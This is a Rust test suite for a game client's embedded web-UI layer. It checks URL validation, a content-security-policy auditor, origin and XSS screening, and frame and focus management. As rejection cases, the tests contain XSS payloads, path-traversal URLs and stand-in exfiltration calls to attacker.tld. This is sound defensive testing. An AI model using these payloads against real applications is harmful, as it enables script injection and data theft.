use std::fs;

use americasm_nui::{
    ActiveNuiView, MAX_NUI_MESSAGE_BYTES, NuiBackendMode, NuiError, NuiManager, RpUiPolicyState,
    STRICT_NUI_CSP, VIRTUAL_HOST_ORIGIN, VirtualHostMapper, audit_nui_asset_csp,
    audit_nui_asset_csp_for, validate_nui_url,
};
use americasm_proto::ShopKind;
use americasm_resources::ResourceCatalog;

#[test]
fn strict_virtual_host_url_origin_and_csp_validation() {
    assert_eq!(
        validate_nui_url("https://americasm-nui.local/americasm-core-ui/ui/index.html"),
        Ok(("americasm-core-ui".to_owned(), "ui/index.html".to_owned()))
    );

    let forbidden_urls = [
        "http://americasm-nui.local/americasm-core-ui/ui/index.html",
        "https://evil.example.com/americasm-core-ui/ui/index.html",
        "file:///C:/Windows/win.ini",
        "javascript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "https://americasm-nui.local/americasm-core-ui/../../bans.json",
        "https://americasm-nui.local/americasm-core-ui/%2e%2e/secret.lua",
        "https://user@americasm-nui.local/americasm-core-ui/ui/index.html",
    ];
    for bad in forbidden_urls {
        assert!(
            matches!(validate_nui_url(bad), Err(NuiError::ForbiddenUrl(_))),
            "expected ForbiddenUrl for '{bad}'"
        );
    }

    // CSP audit rejects inline <script>, inline onclick=, eval(, and external URLs!
    assert!(audit_nui_asset_csp("ui/index.html", "<script>alert(1)</script>").is_err());
    assert!(audit_nui_asset_csp("ui/index.html", "<button onclick=\"go()\">x</button>").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "eval('1+1')").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "fetch('https://attacker.tld/steal')").is_err());
    assert!(
        audit_nui_asset_csp(
            "ui/index.html",
            "<!doctype html><script src=\"https://americasm-nui.local/americasm-core-ui/ui/app.js\"></script>"
        )
        .is_ok()
    );
}

#[test]
fn xml_namespace_identifiers_are_not_network_urls() {
    // SVG files and CSS data-URI SVGs must declare this namespace; it is never fetched.
    let svg = "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\"><path d=\"M0 0\"/></svg>";
    assert!(audit_nui_asset_csp("ui/assets/logo.svg", svg).is_ok());
    let css = ".x{background:url(\"data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg'></svg>\")}";
    assert!(audit_nui_asset_csp("ui/style.css", css).is_ok());
    let css_encoded = ".x{background:url(\"data:image/svg+xml,%3Csvg xmlns=%22http://www.w3.org/2000/svg%22%3E%3C/svg%3E\")}";
    assert!(audit_nui_asset_csp("ui/style.css", css_encoded).is_ok());
    // Anything that only starts like a namespace is still a real URL.
    assert!(audit_nui_asset_csp("ui/app.js", "fetch('http://www.w3.org/2000/svg/../x')").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "fetch('http://www.w3.org/2000/svg.evil.tld')").is_err());
    assert!(audit_nui_asset_csp("ui/app.js", "fetch('http://www.w3.org/')").is_err());
}

#[test]
fn fivem_style_callback_urls_pass_the_audit_but_other_hosts_do_not() {
    let res = Some("my-hud");
    // The usual FiveM page patterns: the host is the page's own resource.
    let ok = [
        "fetch(`https://${GetParentResourceName()}/close`, { method: 'POST' })",
        "fetch('https://' + GetParentResourceName() + '/close')",
        "$.post(\"http://\" + resourceName + \"/buy\", data)",
        "fetch('https://my-hud/close')",
        "fetch('https://cfx-nui-my-hud/close')",
        "fetch(\"https://MY-HUD/close\")",
    ];
    for src in ok {
        assert!(
            audit_nui_asset_csp_for(res, "html/app.js", src).is_ok(),
            "{src}"
        );
    }
    // Real external hosts, look-alike hosts and websockets stay forbidden.
    let bad = [
        "fetch('https://attacker.tld/steal')",
        "fetch('https://my-hud.attacker.tld/steal')",
        "fetch('https://my-hudx/close')",
        "fetch('https://cfx-nui-other/close')",
        "new WebSocket('wss://my-hud/socket')",
        "new WebSocket(`ws://${host}/socket`)",
    ];
    for src in bad {
        assert!(
            audit_nui_asset_csp_for(res, "html/app.js", src).is_err(),
            "{src}"
        );
    }
    // Without a resource name only the computed-host forms pass.
    assert!(audit_nui_asset_csp("html/app.js", "fetch('https://my-hud/close')").is_err());
    assert!(
        audit_nui_asset_csp(
            "html/app.js",
            "fetch(`https://${GetParentResourceName()}/x`)"
        )
        .is_ok()
    );
}

#[test]
fn gradients_are_refused_only_in_americasm_ui_but_security_rules_apply_to_everyone() {
    let css = ".hud { background: linear-gradient(90deg, #000, #333); }";
    assert!(audit_nui_asset_csp_for(Some("americasm-core-ui"), "ui/style.css", css).is_err());
    assert!(audit_nui_asset_csp("ui/style.css", css).is_err());
    assert!(audit_nui_asset_csp_for(Some("qb-hud"), "html/style.css", css).is_ok());
    // Third-party pages still get every security rule.
    for (file, bad) in [
        ("html/index.html", "<script>alert(1)</script>"),
        ("html/index.html", "<button onclick=\"go()\">x</button>"),
        ("html/app.js", "eval('1')"),
        ("html/app.js", "fetch('https://attacker.tld/x')"),
    ] {
        assert!(
            audit_nui_asset_csp_for(Some("qb-hud"), file, bad).is_err(),
            "{bad}"
        );
    }
}

#[test]
fn nui_bridge_origin_xss_rp_lock_and_focus_routing() {
    let mut nui = NuiManager::new_headless();
    assert_eq!(nui.backend_mode(), NuiBackendMode::HeadlessFallback);
    assert!(nui.focus().should_pass_input_to_game());

    nui.register_nui_callback("chat:send", |payload| {
        Ok(format!(r#"{{"ok":true,"echoLen":{}}}"#, payload.len()))
    })
    .unwrap();
    nui.register_nui_callback("character:create", |_| Ok(r#"{"ok":true}"#.to_owned()))
        .unwrap();
    nui.register_nui_callback("shop:applyClothing", |_| Ok(r#"{"ok":true}"#.to_owned()))
        .unwrap();

    // Untrusted origin rejected!
    assert!(matches!(
        nui.dispatch_incoming_callback("https://evil.com", "chat:send", r#"{"msg":"hi"}"#),
        Err(NuiError::UntrustedOrigin(_))
    ));

    // XSS payload rejected!
    assert!(matches!(
        nui.dispatch_incoming_callback(
            VIRTUAL_HOST_ORIGIN,
            "chat:send",
            r#"{"msg":"<script>steal()</script>"}"#
        ),
        Err(NuiError::InvalidPayload(_))
    ));

    // Oversized payload rejected!
    let huge = format!(r#"{{"x":"{}"}}"#, "a".repeat(MAX_NUI_MESSAGE_BYTES));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "chat:send", &huge),
        Err(NuiError::MessageTooLarge { .. })
    ));

    // Legitimate callback succeeds!
    let reply = nui
        .dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "chat:send", r#"{"msg":"hello"}"#)
        .unwrap();
    assert!(reply.contains("\"ok\":true"));

    // First-login Character Creator allowed ONLY before character is locked!
    assert!(nui.open_view(ActiveNuiView::CharacterCreator).is_ok());
    assert!(nui.focus().should_route_keyboard_to_nui());
    assert!(nui.focus().should_route_mouse_to_nui());

    // Once server locks character -> Character Creator closes automatically & cannot reopen!
    nui.set_rp_policy(RpUiPolicyState {
        character_locked: true,
        active_shop_zone: None,
    });
    assert_eq!(nui.focus().active_view, ActiveNuiView::None);
    assert!(matches!(
        nui.open_view(ActiveNuiView::CharacterCreator),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "character:create", r#"{}"#),
        Err(NuiError::RpPolicyDenied(_))
    ));

    // Clothing shop denied outside zone, allowed inside Clothing zone!
    assert!(matches!(
        nui.open_view(ActiveNuiView::ClothingShop),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "shop:applyClothing", r#"{}"#),
        Err(NuiError::RpPolicyDenied(_))
    ));

    nui.set_rp_policy(RpUiPolicyState {
        character_locked: true,
        active_shop_zone: Some(("midtown_clothing_1".to_owned(), ShopKind::Clothing)),
    });
    assert!(nui.open_view(ActiveNuiView::ClothingShop).is_ok());
    assert!(matches!(
        nui.open_view(ActiveNuiView::BarberShop),
        Err(NuiError::RpPolicyDenied(_))
    ));
    assert!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "shop:applyClothing", r#"{"top":5}"#)
            .is_ok()
    );
}

#[test]
fn virtual_host_mapper_serves_only_nui_files_with_strict_csp() {
    let dir = std::env::temp_dir().join(format!(
        "americasm_nui_vhost_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let mod_dir = dir.join("demo-ui");
    fs::create_dir_all(mod_dir.join("ui")).unwrap();
    fs::create_dir_all(mod_dir.join("server")).unwrap();
    fs::write(
        mod_dir.join("resource.toml"),
        r#"
[resource]
name = "demo-ui"
[scripts]
server = ["server/secret.lua"]
[nui]
page = "ui/index.html"
files = ["ui/index.html", "ui/app.js"]
"#,
    )
    .unwrap();
    fs::write(mod_dir.join("server/secret.lua"), "SECRET = 1\n").unwrap();
    fs::write(
        mod_dir.join("ui/index.html"),
        "<!doctype html><html></html>",
    )
    .unwrap();
    fs::write(mod_dir.join("ui/app.js"), "console.log('ok');").unwrap();

    let mut catalog = ResourceCatalog::new(&dir);
    catalog.refresh();
    catalog.start_with_deps("demo-ui").unwrap();

    let resp = VirtualHostMapper::resolve(
        &catalog,
        "https://americasm-nui.local/demo-ui/ui/index.html",
    )
    .expect("resolve NUI html");
    assert_eq!(resp.content_type, "text/html; charset=utf-8");
    assert_eq!(resp.csp_header, STRICT_NUI_CSP);

    // Server script MUST NOT be reachable via NUI virtual host!
    assert!(matches!(
        VirtualHostMapper::resolve(
            &catalog,
            "https://americasm-nui.local/demo-ui/server/secret.lua"
        ),
        Err(NuiError::AssetNotFound(_))
    ));

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn real_cta_core_ui_resource_passes_blake3_vhost_and_strict_csp_audit() {
    let manifest_dir = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let resources_root = manifest_dir
        .parent()
        .and_then(|p| p.parent())
        .expect("workspace root")
        .join("resources");
    let mut catalog = ResourceCatalog::new(&resources_root);
    let (count, errs) = catalog.refresh();
    assert!(errs.is_empty(), "resource manifest errors: {errs:?}");
    assert!(
        count >= 2,
        "expected americasm-core-ui + americasm-freeroam-template"
    );

    catalog
        .start_with_deps("americasm-core-ui")
        .expect("start americasm-core-ui");

    for rel in ["ui/index.html", "ui/style.css", "ui/app.js"] {
        let url = format!("https://americasm-nui.local/americasm-core-ui/{rel}");
        let resp = VirtualHostMapper::resolve(&catalog, &url)
            .unwrap_or_else(|e| panic!("failed to resolve {url}: {e}"));
        assert_eq!(resp.csp_header, STRICT_NUI_CSP);
        assert_eq!(resp.blake3_hex.len(), 64);
        let text = std::str::from_utf8(&resp.body).expect("utf-8 NUI file");
        audit_nui_asset_csp(rel, text)
            .unwrap_or_else(|e| panic!("strict CSP audit failed on {rel}: {e}"));
        if rel == "ui/index.html" {
            assert!(text.contains("Create &amp; Lock Character"));
            assert!(text.contains("shop-clothing-fields"));
            assert!(text.contains("shop-barber-fields"));
            assert!(text.contains("view-browser"));
            assert!(text.contains("view-loading"));
            assert!(text.contains("view-chat"));
            assert!(text.contains("view-scoreboard"));
        }
    }

    // Client Lua script MUST NOT be exposed through the NUI virtual host!
    assert!(matches!(
        VirtualHostMapper::resolve(
            &catalog,
            "https://americasm-nui.local/americasm-core-ui/client/nui_bridge.lua"
        ),
        Err(NuiError::AssetNotFound(_))
    ));
}

#[test]
fn sec16_webview2_probe_ignores_relative_paths_and_non_system32_dlls() {
    assert!(!americasm_nui::probe_system32_dll_datafile(""));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "../WebView2Loader.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        r".\WebView2Loader.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "C:\\Windows\\System32\\kernel32.dll"
    ));
    assert!(!americasm_nui::probe_system32_dll_datafile(
        "cta_nonexistent_planted_dll_12345.dll"
    ));
    #[cfg(windows)]
    assert!(americasm_nui::probe_system32_dll_datafile("kernel32.dll"));
}

#[test]
fn sec17_csp_auditor_rejects_lookalike_origin_svg_script_uppercase_html_and_vhost_enforces_audit() {
    // Lookalike origins & userinfo tricks MUST be rejected!
    for evil in [
        "fetch('https://americasm-nui.local.evil.com/steal')",
        "fetch('https://americasm-nui.local@evil.com/steal')",
        "fetch('https://americasm-nui.local:8443/steal')",
        "new WebSocket('wss://attacker.tld/ws')",
        "new WebSocket('ws://127.0.0.1:9999')",
        "fetch('//attacker.tld/exfil')",
        "setTimeout('alert(1)', 10)",
        "setInterval(\"evil()\", 100)",
        "new Function('return 1')()",
    ] {
        assert!(
            matches!(
                audit_nui_asset_csp("ui/app.js", evil),
                Err(NuiError::CspViolation { .. })
            ),
            "expected CspViolation for JS payload: {evil}"
        );
    }

    // Case-insensitive HTML/XHTML, arbitrary on*= handlers, srcdoc, inline script body, and SVG script MUST fail!
    for (file, markup) in [
        ("ui/INDEX.HTML", "<script>alert(1)</script>"),
        ("ui/page.XHTML", "<img src=x onfocus=\"alert(1)\">"),
        ("ui/index.html", "<div onanimationstart = \"pwn()\"></div>"),
        (
            "ui/index.html",
            "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        ),
        ("ui/index.html", "<script src=\"//evil.tld/a.js\"></script>"),
        (
            "ui/index.html",
            "<script src=\"https://americasm-nui.local/mod/ui/a.js\">inlineBody()</script>",
        ),
        ("ui/icon.SVG", "<svg><script>alert(1)</script></svg>"),
        ("ui/icon.svg", "<svg onload=\"alert(1)\"></svg>"),
    ] {
        assert!(
            matches!(
                audit_nui_asset_csp(file, markup),
                Err(NuiError::CspViolation { .. })
            ),
            "expected CspViolation for '{file}': {markup}"
        );
    }

    // VirtualHostMapper::resolve MUST run audit_nui_asset_csp live before serving bytes & emit hardening headers!
    let dir = std::env::temp_dir().join(format!(
        "americasm_nui_sec17_{}_{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    ));
    let mod_dir = dir.join("sec17-ui");
    fs::create_dir_all(mod_dir.join("ui")).unwrap();
    fs::write(
        mod_dir.join("resource.toml"),
        r#"
[resource]
name = "sec17-ui"
[nui]
page = "ui/bad.HTML"
files = ["ui/bad.HTML", "ui/bad.svg", "ui/good.svg", "ui/good.html"]
"#,
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/bad.HTML"),
        "<img src=x onerror=\"alert(1)\">",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/bad.svg"),
        "<svg><script>alert(1)</script></svg>",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/good.svg"),
        "<svg xmlns=\"http://www.w3.org/2000/svg\"></svg>",
    )
    .unwrap();
    // Note: xmlns URLs in SVG would be external http://; keep clean static SVG without external URLs!
    fs::write(
        mod_dir.join("ui/good.svg"),
        "<svg viewBox=\"0 0 10 10\"><circle r=\"4\"/></svg>",
    )
    .unwrap();
    fs::write(
        mod_dir.join("ui/good.html"),
        "<!doctype html><html><body>OK</body></html>",
    )
    .unwrap();

    let mut catalog = ResourceCatalog::new(&dir);
    catalog.refresh();
    catalog.start_with_deps("sec17-ui").unwrap();

    assert!(matches!(
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/bad.HTML"),
        Err(NuiError::CspViolation { .. })
    ));
    assert!(matches!(
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/bad.svg"),
        Err(NuiError::CspViolation { .. })
    ));
    let svg_resp =
        VirtualHostMapper::resolve(&catalog, "https://americasm-nui.local/sec17-ui/ui/good.svg")
            .expect("clean svg resolves");
    assert_eq!(svg_resp.csp_header, americasm_nui::STRICT_SVG_NUI_CSP);
    assert_eq!(
        svg_resp.x_content_type_options,
        americasm_nui::NUI_X_CONTENT_TYPE_OPTIONS
    );
    assert_eq!(svg_resp.referrer_policy, americasm_nui::NUI_REFERRER_POLICY);

    let html_resp = VirtualHostMapper::resolve(
        &catalog,
        "https://americasm-nui.local/sec17-ui/ui/good.html",
    )
    .expect("clean html resolves");
    assert_eq!(html_resp.csp_header, STRICT_NUI_CSP);
    assert_eq!(html_resp.x_content_type_options, "nosniff");
    assert_eq!(html_resp.referrer_policy, "no-referrer");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn v2_1_split_csp_host_shell_css_gradient_rejection_and_flat_industrial_resources() {
    use americasm_nui::{
        HOST_SHELL_CSS, HOST_SHELL_HTML, HOST_SHELL_JS, STRICT_NUI_FRAME_CSP, STRICT_NUI_HOST_CSP,
        VIRTUAL_HOST_SHELL_CSS_URL, VIRTUAL_HOST_SHELL_JS_URL, VIRTUAL_HOST_SHELL_URL,
    };

    // 1. Split CSP invariants: Host Shell allows framing local iframes & denies being framed;
    //    Child Frames allow being framed ONLY by https://americasm-nui.local.
    assert!(STRICT_NUI_HOST_CSP.contains("frame-src https://americasm-nui.local"));
    assert!(STRICT_NUI_HOST_CSP.contains("frame-ancestors 'none'"));
    assert!(STRICT_NUI_FRAME_CSP.contains("frame-ancestors https://americasm-nui.local"));
    assert!(!STRICT_NUI_FRAME_CSP.contains("frame-ancestors 'none'"));

    // 2. Embedded __host__.{html,css,js} resolve with STRICT_NUI_HOST_CSP and pass strict CSP/CSS audit.
    let empty_catalog = ResourceCatalog::new(std::env::temp_dir().join("nonexistent_nui_dir"));
    for (url, expected_mime) in [
        (VIRTUAL_HOST_SHELL_URL, "text/html; charset=utf-8"),
        (VIRTUAL_HOST_SHELL_CSS_URL, "text/css; charset=utf-8"),
        (
            VIRTUAL_HOST_SHELL_JS_URL,
            "application/javascript; charset=utf-8",
        ),
    ] {
        let resp = VirtualHostMapper::resolve(&empty_catalog, url)
            .unwrap_or_else(|e| panic!("host shell asset {url} must resolve: {e}"));
        assert_eq!(resp.content_type, expected_mime);
        assert_eq!(resp.csp_header, STRICT_NUI_HOST_CSP);
        assert_eq!(resp.blake3_hex.len(), 64);
    }
    audit_nui_asset_csp("__host__.html", HOST_SHELL_HTML).expect("host html passes CSP");
    audit_nui_asset_csp("__host__.css", HOST_SHELL_CSS).expect("host css passes CSP & Design #2");
    audit_nui_asset_csp("__host__.js", HOST_SHELL_JS).expect("host js passes CSP");

    // 3. CSS gradient(...) rejection (Design #2 Flat Industrial fail-closed).
    for bad_css in [
        ".card { background: linear-gradient(90deg, #171A21, #232C39); }",
        ".card { background-image: radial-gradient(circle, #4CA3E8, transparent); }",
        ".ring { background: conic-gradient(#5B8E1C, #4CA3E8); }",
        ".bar { background: repeating-linear-gradient(45deg, #111, #222 10px); }",
        ".Sneaky { background: LINEAR-GRADIENT (180deg, #000, #fff); }",
    ] {
        assert!(
            matches!(
                audit_nui_asset_csp("ui/style.css", bad_css),
                Err(NuiError::CspViolation { .. })
            ),
            "expected CSS gradient rejection for: {bad_css}"
        );
    }
    assert!(
        audit_nui_asset_csp(
            "ui/style.css",
            ".card { background-color: #232C39; border: 1px solid #2E3A4B; backdrop-filter: none; }"
        )
        .is_ok()
    );

    // 4. Verify real workspace NUI resources (americasm-core-ui + americasm-lib) pass BLAKE3,
    //    STRICT_NUI_FRAME_CSP, zero gradients, and zero legacy branding strings.
    let resources_root = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|p| p.parent())
        .expect("workspace root")
        .join("resources");
    let mut catalog = ResourceCatalog::new(&resources_root);
    let (_count, errs) = catalog.refresh();
    assert!(errs.is_empty(), "resource manifest errors: {errs:?}");
    catalog.start_with_deps("americasm-core-ui").unwrap();
    catalog.start_with_deps("americasm-lib").unwrap();

    for (res, files) in [
        (
            "americasm-core-ui",
            ["ui/index.html", "ui/style.css", "ui/app.js"],
        ),
        (
            "americasm-lib",
            ["ui/index.html", "ui/style.css", "ui/app.js"],
        ),
    ] {
        for rel in files {
            let url = format!("https://americasm-nui.local/{res}/{rel}");
            let resp = VirtualHostMapper::resolve(&catalog, &url)
                .unwrap_or_else(|e| panic!("failed to resolve {url}: {e}"));
            assert_eq!(resp.csp_header, STRICT_NUI_FRAME_CSP);
            let text = std::str::from_utf8(&resp.body).expect("utf-8 NUI asset");
            audit_nui_asset_csp(rel, text)
                .unwrap_or_else(|e| panic!("audit failed on {res}/{rel}: {e}"));
            if rel.ends_with(".css") {
                assert!(
                    !text.to_ascii_lowercase().contains("gradient("),
                    "{res}/{rel} must contain ZERO CSS gradients"
                );
            }
            for legacy in ["CTA MULTIPLAYER", "Harbor Server", "SERIES X"] {
                assert!(
                    !text.contains(legacy),
                    "{res}/{rel} must not contain legacy copy '{legacy}'"
                );
            }
        }
    }
}

#[test]
fn v2_1_multiframe_z_order_no_frame_cap_focus_lease_and_inbound_parsing() {
    use americasm_nui::{NuiLayer, parse_inbound_web_message};

    let mut nui = NuiManager::new_headless();
    assert_eq!(nui.backend_mode(), NuiBackendMode::HeadlessFallback);

    // Deterministic z-layers: hud (100), chat (200), modal (300), loading (900).
    nui.mount_frame(
        "loading-ui",
        "https://americasm-nui.local/loading-ui/ui/index.html",
        NuiLayer::Loading,
    )
    .unwrap();
    nui.mount_frame(
        "hud-ui",
        "https://americasm-nui.local/hud-ui/ui/index.html",
        NuiLayer::Hud,
    )
    .unwrap();
    nui.mount_frame(
        "modal-ui",
        "https://americasm-nui.local/modal-ui/ui/index.html",
        NuiLayer::Modal,
    )
    .unwrap();
    nui.mount_frame(
        "chat-ui",
        "https://americasm-nui.local/chat-ui/ui/index.html",
        NuiLayer::Chat,
    )
    .unwrap();

    let frames = nui.mounted_frames();
    let ordered: Vec<(&str, u32)> = frames
        .iter()
        .map(|f| (f.resource.as_str(), f.z_index))
        .collect();
    assert_eq!(
        ordered,
        vec![
            ("hud-ui", 100),
            ("chat-ui", 200),
            ("modal-ui", 300),
            ("loading-ui", 900),
        ]
    );

    // Resource mismatch in URL is rejected.
    assert!(matches!(
        nui.mount_frame(
            "modal-ui",
            "https://americasm-nui.local/other-res/ui/index.html",
            NuiLayer::Modal
        ),
        Err(NuiError::ResourceMismatch { .. })
    ));

    // Focus Lease Ownership: acquiring focus for "modal-ui" sets focus_owner and disables click-through.
    nui.register_resource_callback(
        "modal-ui",
        "modal:save",
        |_| Ok(r#"{"ok":true}"#.to_owned()),
    )
    .unwrap();
    nui.set_nui_focus_for("modal-ui", true, true);
    assert_eq!(nui.focus_owner(), Some("modal-ui"));
    assert!(nui.focus().should_route_keyboard_to_nui());
    assert!(nui.focus().should_route_mouse_to_nui());
    assert!(!nui.focus().should_pass_input_to_game());
    assert!(!nui.surface().input_transparent);

    // SetNuiFocusKeepInput lets game input pass through while NUI remains focused.
    nui.set_nui_focus_keep_input(true);
    assert!(nui.focus().should_pass_input_to_game());
    nui.set_nui_focus_keep_input(false);
    assert!(!nui.focus().should_pass_input_to_game());

    // Unregistering an unrelated resource MUST NOT clear modal-ui's focus lease.
    assert!(!nui.unregister_resource("hud-ui"));
    assert_eq!(nui.focus_owner(), Some("modal-ui"));
    assert!(nui.focus().has_focus);

    // Unregistering focus_owner MUST auto-release focus, cursor, keep_input, frame, and callbacks!
    assert!(nui.unregister_resource("modal-ui"));
    assert_eq!(nui.focus_owner(), None);
    assert!(!nui.focus().has_focus);
    assert!(!nui.focus().has_cursor);
    assert!(nui.surface().input_transparent);
    assert!(matches!(
        nui.dispatch_incoming_callback(VIRTUAL_HOST_ORIGIN, "modal:save", r#"{}"#),
        Err(NuiError::UnknownCallback(_))
    ));

    // No frame cap: the 17th page (once 16 limited a server) and the 100th mount like the first
    // (already have 2 mounted: chat-ui, loading-ui).
    for i in 0..98 {
        let name = format!("extra-ui-{i}");
        let url = format!("https://americasm-nui.local/{name}/ui/index.html");
        nui.mount_frame(&name, &url, NuiLayer::Hud).unwrap();
        if nui.mounted_frame_count() == 16 {
            nui.mount_frame(
                "overflow-ui",
                "https://americasm-nui.local/overflow-ui/ui/index.html",
                NuiLayer::Modal,
            )
            .expect("a 17th page mounts");
            assert_eq!(nui.mounted_frame_count(), 17);
        }
    }
    assert_eq!(nui.mounted_frame_count(), 101);
    assert!(nui.is_frame_activated("extra-ui-97"));

    // Inbound WebMessageReceived parsing enforces exact origin + XSS screening.
    let parsed = parse_inbound_web_message(
        VIRTUAL_HOST_ORIGIN,
        r#"{"__nuiCallback":true,"resource":"americasm-lib","callback":"lib:contextSelect","reqId":7,"payload":{"id":"menu1","index":2}}"#,
    )
    .expect("valid inbound NUI callback");
    assert_eq!(parsed.resource, "americasm-lib");
    assert_eq!(parsed.callback, "lib:contextSelect");
    assert_eq!(parsed.req_id, 7);
    assert!(parsed.payload_json.contains("\"index\":2"));
    assert!(matches!(
        parse_inbound_web_message("https://evil.example", r#"{"callback":"x","payload":{}}"#),
        Err(NuiError::UntrustedOrigin(_))
    ));
    assert!(matches!(
        parse_inbound_web_message(
            VIRTUAL_HOST_ORIGIN,
            r#"{"callback":"x","payload":{"html":"<script>pwn()</script>"}}"#
        ),
        Err(NuiError::InvalidPayload(_))
    ));

    // Live WebView2 attach with invalid HWND=0 degrades cleanly to HeadlessFallback.
    let fallback = NuiManager::attach_live_webview2(
        0,
        std::env::temp_dir().join("americasm_nui_fallback_test"),
        std::sync::Arc::new(|u| Err(NuiError::AssetNotFound(u.to_owned()))),
    );
    assert_eq!(fallback.backend_mode(), NuiBackendMode::HeadlessFallback);
    assert!(
        if cfg!(windows) {
            fallback
                .last_attach_detail()
                .contains("invalid parent HWND")
        } else {
            fallback
                .last_attach_detail()
                .contains("only available on Windows")
        },
        "fallback should expose exact attach failure reason, got '{}'",
        fallback.last_attach_detail()
    );

    // No limit unless the server sets `nui_max_frames`, which takes 1..=256.
    assert_eq!(NuiManager::new_headless().max_frames(), None);
    assert_eq!(nui.set_max_frames(1000), 256);
    assert_eq!(nui.set_max_frames(0), 1);
    assert_eq!(nui.max_frames(), Some(1));
    assert!(matches!(
        nui.mount_frame("extra-over", "https://americasm-nui.local/extra-over/ui/index.html", NuiLayer::Hud),
        Err(NuiError::FrameLimitExceeded { max: 1 })
    ));
    nui.set_max_frames(nui.mounted_frame_count() + 1);
    assert!(
        nui.mount_frame("extra-over", "https://americasm-nui.local/extra-over/ui/index.html", NuiLayer::Hud)
            .is_ok(),
        "a higher limit lets one more frame in"
    );
}

#[test]
fn edge_webview_semver_selection_picks_highest_valid_version() {
    use americasm_nui::{parse_edge_webview_semver, select_best_edge_webview_runtime_in_roots};

    assert_eq!(
        parse_edge_webview_semver("134.0.3124.93"),
        Some((134, 0, 3124, 93))
    );
    assert_eq!(parse_edge_webview_semver("135.1.10"), Some((135, 1, 10, 0)));
    assert_eq!(parse_edge_webview_semver("SetupMetrics"), None);
    assert_eq!(parse_edge_webview_semver("134.0.3124.93.1"), None);
    assert_eq!(parse_edge_webview_semver(""), None);
    assert_eq!(parse_edge_webview_semver(" 134.0.1.0"), None);

    let base = std::env::temp_dir().join(format!("americasm_edgewv_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    let root_a = base.join("root_a");
    let root_b = base.join("root_b");

    // Older valid version in root_a
    let v_old = root_a.join("131.0.2903.86").join("EBWebView").join("x64");
    std::fs::create_dir_all(&v_old).unwrap();
    std::fs::write(v_old.join("EmbeddedBrowserWebView.dll"), b"stub").unwrap();

    // Higher version directory WITHOUT the x64 DLL (must be skipped!)
    let v_incomplete = root_a.join("199.0.0.1").join("EBWebView").join("x64");
    std::fs::create_dir_all(&v_incomplete).unwrap();

    // Non-semver directory (must be skipped!)
    std::fs::create_dir_all(root_a.join("SetupMetrics")).unwrap();

    // Newer valid version in root_b
    let v_new = root_b.join("134.0.3124.93").join("EBWebView").join("x64");
    std::fs::create_dir_all(&v_new).unwrap();
    std::fs::write(v_new.join("EmbeddedBrowserWebView.dll"), b"stub").unwrap();

    let selected = select_best_edge_webview_runtime_in_roots(&[root_a, root_b])
        .expect("should select highest valid EdgeWebView runtime");
    assert_eq!(selected.version, "134.0.3124.93");
    assert_eq!(selected.semver, (134, 0, 3124, 93));
    assert!(selected.dll_path.is_absolute());
    assert!(selected.dll_path.ends_with("EmbeddedBrowserWebView.dll"));

    let _ = std::fs::remove_dir_all(&base);
}

#[test]
fn verified_dll_path_rejects_relative_and_traversal() {
    use std::path::Path;

    use americasm_nui::{is_verified_absolute_dll_path, is_verified_existing_dll};

    assert!(!is_verified_absolute_dll_path(Path::new(
        "WebView2Loader.dll"
    )));
    assert!(!is_verified_absolute_dll_path(Path::new(
        "./WebView2Loader.dll"
    )));
    assert!(!is_verified_absolute_dll_path(Path::new(
        "..\\WebView2Loader.dll"
    )));

    let base = std::env::temp_dir().join(format!("americasm_dllval_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&base);
    std::fs::create_dir_all(&base).unwrap();

    let traversal = base.join("..").join("WebView2Loader.dll");
    assert!(!is_verified_absolute_dll_path(&traversal));

    let not_dll = base.join("EmbeddedBrowserWebView.exe");
    std::fs::write(&not_dll, b"stub").unwrap();
    assert!(!is_verified_absolute_dll_path(&not_dll));
    assert!(!is_verified_existing_dll(&not_dll));

    let valid_dll = base.join("WebView2Loader.dll");
    assert!(is_verified_absolute_dll_path(&valid_dll));
    assert!(!is_verified_existing_dll(&valid_dll));
    std::fs::write(&valid_dll, b"stub").unwrap();
    assert!(is_verified_existing_dll(&valid_dll));

    let _ = std::fs::remove_dir_all(&base);
}

#[cfg(windows)]
#[test]
fn live_windows_edge_webview_runtime_discovery() {
    use americasm_nui::{
        detect_webview2_runtime, discover_edge_webview_runtime, is_verified_existing_dll,
    };

    if let Some(rt) = discover_edge_webview_runtime() {
        assert!(!rt.version.is_empty());
        assert!(rt.semver.0 > 0);
        assert!(is_verified_existing_dll(&rt.dll_path));
        assert!(detect_webview2_runtime());
    }
}

